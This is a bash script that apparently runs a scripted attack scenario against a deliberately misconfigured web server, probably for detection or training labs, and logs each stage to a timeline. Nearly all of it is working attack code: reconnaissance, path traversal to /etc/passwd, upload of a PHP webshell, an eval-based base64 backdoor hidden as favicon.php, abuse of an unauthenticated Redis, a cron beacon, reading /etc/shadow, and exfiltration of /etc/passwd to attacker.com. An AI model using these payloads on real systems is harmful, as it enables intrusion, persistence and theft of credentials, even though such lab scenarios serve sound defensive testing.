#!/bin/bash
#
# Scenario 1: Web Server Misconfiguration - Attack
# Executes multi-stage attack against vulnerable web server
#

set -euo pipefail

TARGET="${TARGET:-localhost}"
TIMELINE_FILE="${SCENARIO_RUN_DIR}/attack_timeline.json"

# Initialize attack timeline
echo "[]" > "$TIMELINE_FILE"

log_attack() {
    local stage="$1"
    local description="$2"
    echo "[ATTACK] $description"

    # Add to timeline
    python3 -c "
import json
import sys
timeline = json.load(open('$TIMELINE_FILE'))
timeline.append({
    'timestamp': '$(date -u +"%Y-%m-%dT%H:%M:%SZ")',
    'epoch': $(date +%s),
    'stage': '$stage',
    'description': '$description'
})
json.dump(timeline, open('$TIMELINE_FILE', 'w'), indent=2)
" 2>/dev/null || echo "Warning: Failed to update timeline"
}

log_attack "start" "Beginning attack sequence"

# Stage 1: Reconnaissance
log_attack "reconnaissance" "Port scanning and service enumeration"
nmap -sV -p 80,6379 $TARGET -oN /tmp/nmap_scan.txt >/dev/null 2>&1 || true
sleep 2

log_attack "reconnaissance" "Directory enumeration"
curl -s http://$TARGET/ >/dev/null
curl -s http://$TARGET/uploads/ >/dev/null
curl -s http://$TARGET/files/ >/dev/null
sleep 2

# Stage 2: Directory Traversal Attempt
log_attack "initial_access" "Directory traversal attempt"
curl -s "http://$TARGET/index.php?file=../../../../etc/passwd" >/dev/null || true
sleep 2

curl -s "http://$TARGET/index.php?file=../../../../var/www/html/upload.php" >/dev/null || true
sleep 2

# Stage 3: Webshell Upload
log_attack "execution" "Uploading webshell"

# Create webshell
WEBSHELL_CONTENT='<?php system($_GET["cmd"]); ?>'

# Upload webshell via curl
cat > /tmp/webshell.php <<EOF
$WEBSHELL_CONTENT
EOF

curl -s -F "file=@/tmp/webshell.php" http://$TARGET/upload.php >/dev/null 2>&1 || true
sleep 3

# Stage 4: Webshell Execution
log_attack "execution" "Executing commands via webshell"

# Test webshell
curl -s "http://$TARGET/uploads/webshell.php?cmd=id" >/dev/null 2>&1 || true
sleep 2

curl -s "http://$TARGET/uploads/webshell.php?cmd=whoami" >/dev/null 2>&1 || true
sleep 2

curl -s "http://$TARGET/uploads/webshell.php?cmd=ls+-la+/var/www" >/dev/null 2>&1 || true
sleep 2

# Stage 5: Enumeration via webshell
log_attack "lateral_movement" "System enumeration via webshell"

curl -s "http://$TARGET/uploads/webshell.php?cmd=netstat+-tuln" >/dev/null 2>&1 || true
sleep 2

curl -s "http://$TARGET/uploads/webshell.php?cmd=ps+aux" >/dev/null 2>&1 || true
sleep 2

# Stage 6: Redis Abuse
log_attack "lateral_movement" "Exploiting Redis without authentication"

# Connect to Redis and run commands
redis-cli -h $TARGET ping >/dev/null 2>&1 || true
sleep 1

redis-cli -h $TARGET INFO >/dev/null 2>&1 || true
sleep 1

redis-cli -h $TARGET CONFIG GET dir >/dev/null 2>&1 || true
sleep 2

# Attempt to use Redis for persistence
redis-cli -h $TARGET SET malicious_key "malicious_value" >/dev/null 2>&1 || true
sleep 1

# Stage 7: Persistence Attempt
log_attack "persistence" "Attempting to establish persistence"

# Try to write backdoor via webshell
BACKDOOR='<?php eval(base64_decode($_POST["payload"])); ?>'
curl -s "http://$TARGET/uploads/webshell.php?cmd=echo+'$BACKDOOR'+>+/var/www/html/favicon.php" >/dev/null 2>&1 || true
sleep 2

# Try to create cron job via webshell
curl -s "http://$TARGET/uploads/webshell.php?cmd=echo+'*/5+*+*+*+*+curl+http://attacker.com/beacon'+>>+/tmp/evil.cron" >/dev/null 2>&1 || true
sleep 2

# Stage 8: Data Exfiltration Attempt
log_attack "exfiltration" "Attempting data exfiltration"

# Read sensitive files
curl -s "http://$TARGET/uploads/webshell.php?cmd=cat+/etc/passwd" >/dev/null 2>&1 || true
sleep 1

curl -s "http://$TARGET/uploads/webshell.php?cmd=cat+/etc/shadow" >/dev/null 2>&1 || true
sleep 1

# Attempt to exfiltrate via curl (to non-existent C2)
curl -s "http://$TARGET/uploads/webshell.php?cmd=curl+-d+@/etc/passwd+http://attacker.com/exfil" >/dev/null 2>&1 || true
sleep 2

log_attack "complete" "Attack sequence complete"

echo "[ATTACK] All attack stages executed"
echo "[ATTACK] Timeline saved to: $TIMELINE_FILE"

exit 0
